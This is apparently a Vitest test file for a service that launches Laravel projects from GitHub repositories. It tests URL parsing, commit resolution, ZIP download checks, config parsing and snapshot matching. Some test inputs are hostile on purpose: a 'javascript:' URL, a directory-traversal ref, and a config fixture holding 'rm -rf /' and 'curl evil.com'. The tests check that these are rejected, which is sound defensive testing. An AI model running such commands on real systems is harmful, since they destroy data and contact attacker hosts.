import { describe, it, expect, vi, beforeEach } from "vitest";
import { zipSync, strToU8 } from "fflate";
import {
  parseGitHubLauncherUrl,
  resolveGitHubRepoAndCommit,
  downloadGitHubArchive,
  parseLaravelPlaygroundConfig,
  validateLaravelProjectCompatibility,
  validateSavedProjectSnapshot,
} from "./githubLauncherService";
import {
  generateGitHubProjectId,
  findMatchingSavedGitHubProject,
  generateProjectSnapshotName,
  type ProjectRecord,
} from "../ui/projects/projectService";
import type { ProjectAnalysis } from "./types";

describe("GitHub Launcher Service", () => {
  describe("parseGitHubLauncherUrl", () => {
    it("parses basic repository without ref or path", () => {
      const res = parseGitHubLauncherUrl("?repo=lubusIN/gymie");
      expect(res).toEqual({
        owner: "lubusIN",
        repo: "gymie",
        ref: undefined,
        path: undefined,
      });
    });

    it("parses repository with ref and path", () => {
      const res = parseGitHubLauncherUrl("?repo=lubusIN/gymie&ref=3.x&path=/login");
      expect(res).toEqual({
        owner: "lubusIN",
        repo: "gymie",
        ref: "3.x",
        path: "/login",
      });
    });

    it("strips trailing .git and leading/trailing slashes from repo parameter", () => {
      const res = parseGitHubLauncherUrl("?repo=/laravel/laravel.git/");
      expect(res).toEqual({
        owner: "laravel",
        repo: "laravel",
        ref: undefined,
        path: undefined,
      });
    });

    it("normalizes path by prepending a slash if omitted", () => {
      const res = parseGitHubLauncherUrl("?repo=user/project&path=dashboard");
      expect(res?.path).toBe("/dashboard");
    });

    it("rejects dangerous URL schemes in path parameter", () => {
      const res = parseGitHubLauncherUrl("?repo=user/project&path=javascript:alert(1)");
      expect(res?.path).toBeUndefined();
    });

    it("sanitizes ref containing directory traversal", () => {
      const res = parseGitHubLauncherUrl("?repo=user/project&ref=../../main");
      expect(res?.ref).toBeUndefined();
    });

    it("returns null when repo parameter is missing or malformed", () => {
      expect(parseGitHubLauncherUrl("")).toBeNull();
      expect(parseGitHubLauncherUrl("?other=val")).toBeNull();
      expect(parseGitHubLauncherUrl("?repo=singlename")).toBeNull();
      expect(parseGitHubLauncherUrl("?repo=too/many/parts")).toBeNull();
      expect(parseGitHubLauncherUrl("?repo=bad@user/project")).toBeNull();
    });
  });

  describe("Deterministic Project & Snapshot Identifiers", () => {
    it("generates deterministic and isolated project IDs for different repos and versions", () => {
      const id1 = generateGitHubProjectId("lubusIN", "gymie", "3.x", "95066e80eba6cb022013e9c23720d71b7e6c353e");
      const id2 = generateGitHubProjectId("lubusIN", "gymie", "main", "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0");
      const id3 = generateGitHubProjectId("laravel", "laravel", "12.x", "95066e80eba6cb022013e9c23720d71b7e6c353e");

      expect(id1).toBe("gh-lubusin-gymie-95066e80eb");
      expect(id2).toBe("gh-lubusin-gymie-a1b2c3d4e5");
      expect(id3).toBe("gh-laravel-laravel-95066e80eb");

      // Verify IDs are unique and cannot collide
      expect(id1).not.toBe(id2);
      expect(id1).not.toBe(id3);

      const snap1 = generateProjectSnapshotName(id1);
      expect(snap1).toBe("proj-snap-gh-lubusin-gymie-95066e80eb");
    });
  });

  describe("resolveGitHubRepoAndCommit", () => {
    beforeEach(() => {
      vi.restoreAllMocks();
    });

    it("resolves repo default branch and commit SHA from GitHub API", async () => {
      const fetchMock = vi.fn(async (input: any) => {
        const url = String(input);
        if (url.includes("/repos/lubusIN/gymie/commits/3.x")) {
          return new Response(JSON.stringify({ sha: "95066e80eba6cb022013e9c23720d71b7e6c353e" }), { status: 200 });
        }
        if (url.includes("/repos/lubusIN/gymie")) {
          return new Response(JSON.stringify({ default_branch: "main", description: "Gym management system" }), {
            status: 200,
          });
        }
        return new Response("Not Found", { status: 404 });
      });
      globalThis.fetch = fetchMock as any;

      const res = await resolveGitHubRepoAndCommit("lubusIN", "gymie", "3.x");
      expect(res.owner).toBe("lubusIN");
      expect(res.repo).toBe("gymie");
      expect(res.ref).toBe("3.x");
      expect(res.commitSha).toBe("95066e80eba6cb022013e9c23720d71b7e6c353e");
      expect(res.defaultBranch).toBe("main");
      expect(res.description).toBe("Gym management system");
    });

    it("falls back to default branch when ref is omitted", async () => {
      const fetchMock = vi.fn(async (input: any) => {
        const url = String(input);
        if (url.includes("/repos/laravel/laravel/commits/12.x")) {
          return new Response(JSON.stringify({ sha: "f7d8c9b0a1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6" }), { status: 200 });
        }
        if (url.includes("/repos/laravel/laravel")) {
          return new Response(JSON.stringify({ default_branch: "12.x" }), { status: 200 });
        }
        return new Response("Not Found", { status: 404 });
      });
      globalThis.fetch = fetchMock as any;

      const res = await resolveGitHubRepoAndCommit("laravel", "laravel");
      expect(res.ref).toBe("12.x");
      expect(res.commitSha).toBe("f7d8c9b0a1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6");
    });

    it("throws a clear error when repository is not found or private", async () => {
      globalThis.fetch = vi.fn(async () => new Response("Not Found", { status: 404 })) as any;

      await expect(resolveGitHubRepoAndCommit("private-user", "secret-repo")).rejects.toThrow(
        'Repository "private-user/secret-repo" was not found or is private. Only public GitHub repositories are supported.'
      );
    });
  });

  describe("downloadGitHubArchive", () => {
    it("downloads and verifies valid zip archive", async () => {
      const fakeZipBytes = zipSync({
        "artisan": strToU8("#!/usr/bin/env php\n"),
        "composer.json": strToU8(JSON.stringify({ name: "test/app" })),
      });

      globalThis.fetch = vi.fn(async () => {
        return new Response(fakeZipBytes.buffer as ArrayBuffer, {
          status: 200,
          headers: { "Content-Type": "application/zip" },
        });
      }) as any;

      const buffer = await downloadGitHubArchive("owner", "repo", "main");
      expect(buffer).toBeDefined();
      expect(buffer.byteLength).toBeGreaterThan(0);
      const u8 = new Uint8Array(buffer);
      expect(u8[0]).toBe(0x50);
      expect(u8[1]).toBe(0x4b);
    });

    it("throws an error when downloaded payload is not a valid zip", async () => {
      globalThis.fetch = vi.fn(async () => {
        return new Response(new TextEncoder().encode("Not a zip file error message"), {
          status: 200,
          headers: { "Content-Type": "text/plain" },
        });
      }) as any;

      await expect(downloadGitHubArchive("owner", "repo", "main")).rejects.toThrow(
        'The downloaded archive for "owner/repo" is not a valid ZIP file.'
      );
    });
  });

  describe("parseLaravelPlaygroundConfig (.laravel-playground.json)", () => {
    it("parses valid .laravel-playground.json configuration", () => {
      const config = {
        php: "8.4",
        entryRoute: "/login",
        env: {
          APP_NAME: "Custom Gymie",
          SESSION_DRIVER: "file",
        },
        database: {
          type: "sqlite",
          migrate: true,
          seed: true,
          seeder: "CustomSeeder",
        },
        assets: {
          install: true,
          build: true,
        },
      };

      const zipBytes = zipSync({
        ".laravel-playground.json": strToU8(JSON.stringify(config)),
      });

      const parsed = parseLaravelPlaygroundConfig(zipBytes);
      expect(parsed).not.toBeNull();
      expect(parsed?.php).toBe("8.4");
      expect(parsed?.entryRoute).toBe("/login");
      expect(parsed?.env?.APP_NAME).toBe("Custom Gymie");
      expect(parsed?.env?.SESSION_DRIVER).toBe("file");
      expect(parsed?.database?.migrate).toBe(true);
      expect(parsed?.database?.seed).toBe(true);
      expect(parsed?.database?.seeder).toBe("CustomSeeder");
      expect(parsed?.assets?.build).toBe(true);
    });

    it("rejects unauthorized custom script execution keys", () => {
      const warnSpy = vi.spyOn(console, "warn").mockImplementation(() => {});
      const maliciousConfig = {
        php: "8.4",
        scripts: ["rm -rf /", "curl evil.com"],
        postInstall: "npm run evil",
      };

      const zipBytes = zipSync({
        ".laravel-playground.json": strToU8(JSON.stringify(maliciousConfig)),
      });

      const parsed = parseLaravelPlaygroundConfig(zipBytes);
      expect(parsed?.php).toBe("8.4");
      expect((parsed as any)?.scripts).toBeUndefined();
      expect((parsed as any)?.postInstall).toBeUndefined();
      expect(warnSpy).toHaveBeenCalled();
      warnSpy.mockRestore();
    });

    it("returns null when .laravel-playground.json is absent", () => {
      const zipBytes = zipSync({
        "composer.json": strToU8("{}"),
      });
      expect(parseLaravelPlaygroundConfig(zipBytes)).toBeNull();
    });
  });

  describe("validateLaravelProjectCompatibility", () => {
    it("passes for valid Laravel project", () => {
      const analysis: Partial<ProjectAnalysis> = {
        isLaravel: true,
        phpCompatibility: {
          compatible: true,
          runtimeVersion: "8.3",
          rootPhpRequirement: "^8.3",
          rootRequiresNewerPhp: false,
          rootSatisfied: true,
          platformOverride: null,
          incompatiblePackages: [],
          missingExtensions: [],
          canInstallCompatible: true,
          summary: "Compatible",
        },
      };
      const res = validateLaravelProjectCompatibility(analysis as ProjectAnalysis);
      expect(res.compatible).toBe(true);
    });

    it("fails when project is not recognized as Laravel", () => {
      const analysis: Partial<ProjectAnalysis> = {
        isLaravel: false,
      };
      const res = validateLaravelProjectCompatibility(analysis as ProjectAnalysis);
      expect(res.compatible).toBe(false);
      expect(res.error).toContain("not a recognized Laravel application");
    });

    it("fails when PHP version is unsupported", () => {
      const analysis: Partial<ProjectAnalysis> = {
        isLaravel: true,
        phpCompatibility: {
          compatible: false,
          canSwitchRuntime: false,
          rootPhpRequirement: "^7.4",
          runtimeVersion: "8.3",
          rootRequiresNewerPhp: false,
          rootSatisfied: false,
          platformOverride: null,
          incompatiblePackages: [],
          missingExtensions: [],
          canInstallCompatible: false,
          summary: "Incompatible",
        },
      };
      const res = validateLaravelProjectCompatibility(analysis as ProjectAnalysis);
      expect(res.compatible).toBe(false);
      expect(res.error).toContain("requires PHP ^7.4");
    });
  });

  describe("Returning Visit & Snapshot Validation", () => {
    it("finds matching saved project by owner, repo, and commit SHA", () => {
      const records: ProjectRecord[] = [
        {
          id: "proj-1",
          name: "Standard Project",
          lastOpenedAt: 1000,
          createdAt: 1000,
        },
        {
          id: "gh-lubusin-gymie-95066e80eb",
          name: "lubusIN/gymie",
          snapshotName: "proj-snap-gh-lubusin-gymie-95066e80eb",
          lastOpenedAt: 2000,
          createdAt: 2000,
          gitHubRepo: {
            owner: "lubusIN",
            repo: "gymie",
            ref: "3.x",
            commitSha: "95066e80eba6cb022013e9c23720d71b7e6c353e",
            targetPath: "/login",
          },
        },
      ];

      const match = findMatchingSavedGitHubProject(
        records,
        "lubusIN",
        "gymie",
        "95066e80eba6cb022013e9c23720d71b7e6c353e"
      );
      expect(match).not.toBeNull();
      expect(match?.id).toBe("gh-lubusin-gymie-95066e80eb");

      // Non-matching commit
      const nonMatch = findMatchingSavedGitHubProject(
        records,
        "lubusIN",
        "gymie",
        "different-sha-1234567890"
      );
      expect(nonMatch).toBeNull();
    });

    it("validates saved project snapshot existence in IndexedDB", async () => {
      const mockApi = {
        listSnapshots: vi.fn(async () => [
          { name: "proj-snap-gh-lubusin-gymie-95066e80eb", updatedAt: new Date().toISOString() },
        ]),
      };

      const exists = await validateSavedProjectSnapshot(
        mockApi as any,
        "proj-snap-gh-lubusin-gymie-95066e80eb"
      );
      expect(exists).toBe(true);

      const notExists = await validateSavedProjectSnapshot(
        mockApi as any,
        "proj-snap-missing"
      );
      expect(notExists).toBe(false);
    });
  });
});
